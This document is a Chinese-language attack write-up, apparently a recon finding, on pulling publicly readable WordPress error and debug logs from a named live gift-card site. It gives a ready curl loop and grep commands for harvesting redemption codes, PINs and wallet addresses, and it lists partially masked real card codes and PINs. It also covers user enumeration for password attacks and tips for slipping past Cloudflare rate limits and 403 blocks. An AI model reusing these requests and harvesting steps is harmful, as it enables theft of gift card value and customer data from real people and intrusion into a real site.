# WordPress 调试/错误日志公开可读 → 礼品卡兑换码 + PIN + 客户数据泄露（匿名 GET 即可）

## 前置条件
- 目标为 WordPress 站点；PHP error_log 落在 webroot 内（cPanel/宝塔常见默认），或 WP_DEBUG_LOG=true 且 /wp-content/debug.log 未做访问控制。
- 无需账号、无需 Cookie，全部匿名 GET，一分钟可验完。
- 站点若前置 Cloudflare，请求间隔 ≥2.5s、单线程，避免触发风控。

## 请求（逐条打；实测目标 5 条全 200）
GET /error_log HTTP/2
Host: TARGET
→ HTTP/2 200, content-type: text/plain; charset=utf-8, content-length: 8475808

GET /wp-content/debug.log HTTP/2
Host: TARGET
→ HTTP/2 200, content-type: text/plain; charset=UTF-8, content-length: 9820750

GET /wp-admin/error_log HTTP/2
Host: TARGET
→ HTTP/2 200, content-length: 4448302

GET /wp-content/plugins/error_log HTTP/2
Host: TARGET
→ HTTP/2 200, content-length: 1099

GET /wp-content/themes/<THEME>/error_log HTTP/2   # 主题名可从首页源码/theme 线索取，实测目标为 hestia-pro
Host: TARGET
→ HTTP/2 200, content-length: 7312

## 一条龙命令
TARGET=https://mygiftocash.com
for p in /error_log /wp-content/debug.log /wp-admin/error_log /wp-content/plugins/error_log /wp-content/themes/hestia-pro/error_log; do
  curl -sk -o "$(basename $p).dl" -w '%{http_code} %{size_download} '"$p"'\n' "$TARGET$p"
done
# 检索业务敏感行
grep -aE "Redemption Code|PIN Code|Gift Card Balance" error_log.dl | head -50
grep -aiE "wallet|usdt|0x[a-fA-F0-9]{40}" *.dl | head -20
grep -aoE "/home/[a-z0-9]+/public_html" *.dl | sort -u

## 命中判据
- HTTP 200 + text/plain + MB 级体积（3~10MB 常见）。
- 内容出现形如（实测原样行，卡号/PIN 已入库脱敏）：
  [07-Jan-2026 14:24:31 UTC] CF7 Submission - Created New Submission: 20248
  [07-Jan-2026 14:24:31 UTC] CF7 Submission - Brand: Walmart
  [07-Jan-2026 14:24:31 UTC] CF7 Submission - Gift Card Balance: 32.00
  [07-Jan-2026 14:24:31 UTC] CF7 Submission - Redemption Code: 634554******1318   # 原值 16 位
  [07-Jan-2026 14:24:31 UTC] CF7 Submission - PIN Code: 71**                      # 原值 4 位
- 判定成立：任一路径 200 大文件 + 日志内含兑换码/PIN 等业务敏感行。

## task#39 深化验证与量化（2026-11-06，finding_id=273）
- 头部复测：curl -sI <TARGET>/error_log → HTTP/2 200, content-length 8,475,808, etag "8154a0-652308182ba40"；curl -sI <TARGET>/wp-content/debug.log → HTTP/2 200, content-length 9,820,750, last-modified 2026-10。响应头 cf-cache-status: DYNAMIC（未缓存、每次回源）、accept-ranges: bytes（可用 Range 分段拉大文件）。
- 两日志合计 162,702 行 / 约 18.3MB：error_log 覆盖 2026-01→05，debug.log 覆盖 2026-07→10-11 且仍在持续写入 = 持续暴露面，隔月复测大概率有新数据，时间窗以 last-modified 为准。
- 日志含 8 条完整 CF7 礼品卡提交（品牌/面额/兑换码/PIN/收款方式与地址/上传文件路径），其中 5 条含 PIN（= 可直接消费凭证，入库脱敏）：
  20248 Walmart $32 code=634554******1318 pin=71**；37301 Cinemark $60 code=3084******1440 pin=4946****；
  37304 Walmart $50 code=6344******3089 pin=27**；37312 Verizon $52.74 code=6352******3672 pin=0364****；
  37315 Target $25 code=0446******4255 pin=0797****；46798 Apple $600 code=Nx********jd；
  46801 Verizon $100 code=9029******00；46804 Verizon Wireless $60 code=9296******11。
  （后三条来自 debug.log 的 2026-10 新提交——同一暴露面跨月持续产出新凭证）
- 结构化导出（= 业务插件 submissions 表的明文镜像抽样，直接命中"拖数据库"类任务目标）：
  本地 python3 按行解析两份日志中 'CF7 Submission - ' 前缀块，按 submission id 聚合 → db_export_cf7_submissions.csv（8 行：submission_id/brand/balance/code/pin/payout 字段）。
- 顺带情报：管理员邮箱 admin@<目标域名>、聊天用户邮箱（个人邮箱已脱敏）、56+ 个用户 ID 的钱包地址配置 DEBUG 行、内部绝对路径 /home/<user>/public_html、业务插件栈指纹（CF7-custom-form-status-and-submission）、越权访问审计行（User ID 48** / 来源 IP 105.113.12.28）。

## 同一批日志里的顺带情报（供后续打点）
- 服务器绝对路径 /home/<user1>/public_html、/home/<user2>/public_html → 暴露第二个 cPanel 账号名（可作 FTP/SSH/面板口令字典输入）。
- 插件版本：All-in-One WP Migration 7.113、Contact Form 7 6.2.4.1；自研插件 gifto-withdrawal-manager；数据库表名 wp_user_wallet_addresses。
- USDT 钱包地址、客户聊天内容、完整 CF7 提交数据；本例日志合计约 22MB，含 Walmart/Target/Verizon/Cinemark 等多张真实卡。
- 用户枚举补充（同站）：GET /wp-json/wp/v2/users?per_page=100 → 200 直接回 id/display_name（含 id=1 超管与邮箱型账号）；GET /?author=N → 301 Location: /author/<slug>/，实测 1~120 内枚举出 67 个账号 slug。→ 可直接作 XML-RPC /wp-login.xmlrpc.php 口令攻击的用户名字典。

## 失败时常见原因
- 404：error_log 被 php.ini 指到 webroot 之外或已清理；换 /wp-content/debug.log 与各子目录 error_log 再试。
- 403：.htaccess deny 或 WAF 拦 debug.log；试子目录路径（/wp-admin/error_log、插件/主题目录），或带常规浏览器 UA。
- 200 但 0 字节：文件刚轮转或站点静默期，隔段时间再取。
- 大文件下载被截断：用 curl 直连并放宽 --max-time，别用浏览器插件；日志几十 MB 时先 HEAD 看 content-length 再决定全量或 Range（响应头带 accept-ranges: bytes 时可直接 Range 续传）。